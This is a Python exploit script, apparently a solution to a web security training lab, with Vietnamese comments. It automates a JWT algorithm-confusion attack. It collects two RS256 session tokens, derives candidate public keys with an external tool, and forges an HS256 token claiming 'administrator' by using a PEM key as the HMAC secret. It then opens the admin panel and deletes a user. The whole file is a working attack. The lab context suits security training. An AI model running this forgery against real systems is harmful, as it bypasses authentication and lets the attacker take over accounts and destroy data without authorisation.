# python jwt_attacks_solution_8.py -t https://0a5d00ab04f0cc3582dc4301007300b4.web-security-academy.net/ -u wiener -p peter --proxy http://127.0.0.1:8080 --cleanup

import httpx
import re
import argparse
import base64
import json
import hmac
import hashlib
import time
import subprocess
import os
import sys


class JWTAttackExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )
        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        match = re.findall(r'(?<=name="csrf"\svalue=")[^"]+', html_text)
        return match[0] if match else None

    @staticmethod
    def b64url_decode(data: str) -> bytes:
        return base64.urlsafe_b64decode(data + '=' * (-len(data) % 4))

    @staticmethod
    def b64url_encode(data: bytes) -> str:
        return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

    def decode_jwt(self, token: str):
        header_b64, payload_b64, signature = token.split('.')
        return (
            json.loads(self.b64url_decode(header_b64)),
            json.loads(self.b64url_decode(payload_b64)),
            signature
        )

    def build_jwt_hs256(self, header: dict, payload: dict, secret: bytes) -> str:
        header_b64 = self.b64url_encode(json.dumps(header, separators=(',', ':')).encode())
        payload_b64 = self.b64url_encode(json.dumps(payload, separators=(',', ':')).encode())
        signing_input = f"{header_b64}.{payload_b64}".encode()
        signature = hmac.new(secret, signing_input, hashlib.sha256).digest()
        return f"{header_b64}.{payload_b64}.{self.b64url_encode(signature)}"

    def login(self, username, password):
        res = self.session.get(f"{self.url}/login")
        csrf = self.extract_csrf_token(res.text)
        res = self.session.post(
            f"{self.url}/login",
            data={"username": username, "password": password, "csrf": csrf},
            follow_redirects=False
        )
        print(f"[*] POST /login → {res.status_code}")
        return res

    def get_session_jwt(self) -> str:
        token = self.session.cookies.get("session")
        if not token:
            raise RuntimeError("Không tìm thấy cookie 'session'")
        return token

    def get_admin_panel(self, token: str):
        return self.session.get(
            f"{self.url}/admin",
            headers={"Cookie": f"session={token}"},
            follow_redirects=False
        )

    def delete_user(self, token: str, username: str):
        return self.session.get(
            f"{self.url}/admin/delete?username={username}",
            headers={"Cookie": f"session={token}"},
            follow_redirects=False
        )

    def check_solved(self):
        res = self.session.get(f"{self.url}/")
        return "Congratulations, you solved the lab!" in res.text

    def run_jwt_forgery(self, token1, token2, tool_dir):
        """Gọi jwt_forgery.py trong venv để tìm PEM."""
        if os.name == 'nt':
            venv_python = os.path.join(tool_dir, "venv", "Scripts", "python.exe")
        else:
            venv_python = os.path.join(tool_dir, "venv", "bin", "python")
        
        if not os.path.exists(venv_python):
            print(f"[!] Không tìm thấy venv tại {venv_python}")
            print(f"[!] Dùng Python hiện tại: {sys.executable}")
            venv_python = sys.executable  # ← chính là venv của bạn
        
        print(f"\n[*] Chạy jwt_forgery.py từ {tool_dir}...")
        cmd = [venv_python, "jwt_forgery.py", token1, token2]
        result = subprocess.run(cmd, cwd=tool_dir, capture_output=True, text=True)
        
        if result.returncode != 0:
            print(f"[-] Lỗi khi chạy tool:\n{result.stderr}")
            raise RuntimeError("jwt_forgery.py failed")
        
        pem_files = re.findall(r'Written to (\S+\.pem)', result.stdout)
        if not pem_files:
            print(result.stdout)
            raise RuntimeError("Không tìm thấy file PEM nào được tạo.")
        
        print(f"[+] Tool đã tạo các file PEM: {pem_files}")
        return pem_files
    
    def cleanup_pem_files(self, tool_dir, pem_files):
        """Xóa các file PEM tạm sau khi exploit xong."""
        for pem_file in pem_files:
            pem_path = os.path.join(tool_dir, pem_file)
            if os.path.exists(pem_path):
                try:
                    os.remove(pem_path)
                    print(f"    [*] Đã xóa: {pem_file}")
                except Exception as e:
                    print(f"    [!] Không xóa được {pem_file}: {e}")


def main():
    parser = argparse.ArgumentParser(description="Lab: JWT authentication bypass via algorithm confusion with no exposed key")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    parser.add_argument("--tool-dir", default=os.path.join(os.path.dirname(__file__), "rsa_sign2n", "standalone"), help="Đường dẫn tới thư mục chứa jwt_forgery.py")
    parser.add_argument("--cleanup", action="store_true", help="Xóa file PEM sau khi chạy xong")
    args = parser.parse_args()

    exploit_bot = JWTAttackExploit(args.target, args.username, args.password, args.proxy)

    # STEP 1 & 2: Login 2 lần lấy 2 token (cùng kid, khác exp)
    print("\n[*] STEP 1: Login lần 1 → token 1")
    res = exploit_bot.login(args.username, args.password)
    if res.status_code != 302: return
    token1 = exploit_bot.get_session_jwt()

    print("\n[*] STEP 2: Login lần 2 → token 2")
    time.sleep(1)  # Đảm bảo exp khác nhau
    res = exploit_bot.login(args.username, args.password)
    if res.status_code != 302: return
    token2 = exploit_bot.get_session_jwt()

    # STEP 3: Decode để lấy kid và payload gốc
    print("\n[*] STEP 3: Decode token")
    header1, payload1, _ = exploit_bot.decode_jwt(token1)
    kid = header1.get("kid")
    print(f"    kid: {kid}")

    # STEP 4: Gọi tool tìm n & PEM
    print("\n[*] STEP 4: Gọi tool jwt_forgery.py để suy ra n")
    pem_files = exploit_bot.run_jwt_forgery(token1, token2, args.tool_dir)

    # STEP 5: Thử từng file PEM (thường X.509 thành công, PKCS1 thất bại)
    print("\n[*] STEP 5: Ký token với sub='administrator' và thử từng PEM")
    forged_header = {"kid": kid, "alg": "HS256"}
    forged_payload = dict(payload1)
    forged_payload["sub"] = "administrator"
    forged_payload["exp"] = int(time.time()) + 7200

    forged_token = None
    for pem_file in pem_files:
        pem_path = os.path.join(args.tool_dir, pem_file)
        if not os.path.exists(pem_path):
            # Thử tìm trong thư mục hiện tại nếu tool lưu ở đó
            pem_path = pem_file

        with open(pem_path, "rb") as f:
            pem_bytes = f.read().replace(b'\r\n', b'\n')
        
        print(f"\n    --> Thử với {pem_file} ...")
        token_candidate = exploit_bot.build_jwt_hs256(forged_header, forged_payload, secret=pem_bytes)
        res = exploit_bot.get_admin_panel(token_candidate)
        print(f"        GET /admin → {res.status_code}")
        
        if res.status_code == 200:
            forged_token = token_candidate
            print(f"    [+] THÀNH CÔNG với {pem_file}!")
            break
        else:
            print(f"    [-] Thất bại với {pem_file}")

    if not forged_token:
        print("[-] Không có PEM nào hoạt động. Dừng.")
        return

    # STEP 6: Xóa carlos
    print("\n[*] STEP 6: Xóa user 'carlos'")
    res = exploit_bot.delete_user(forged_token, "carlos")
    print(f"    GET /admin/delete?username=carlos → {res.status_code}")

    # STEP 7: Check solved
    print("\n[*] STEP 7: Kiểm tra trạng thái lab")
    time.sleep(1)
    if exploit_bot.check_solved():
        print("[+] Solved lab!")
    else:
        print("[-] Chưa solved.")
        
    # STEP 8: Cleanup PEM files
    if args.cleanup:
        print("\n[*] STEP 8: Dọn dẹp file PEM tạm")
        exploit_bot.cleanup_pem_files(args.tool_dir, pem_files)


if __name__ == "__main__":
    main()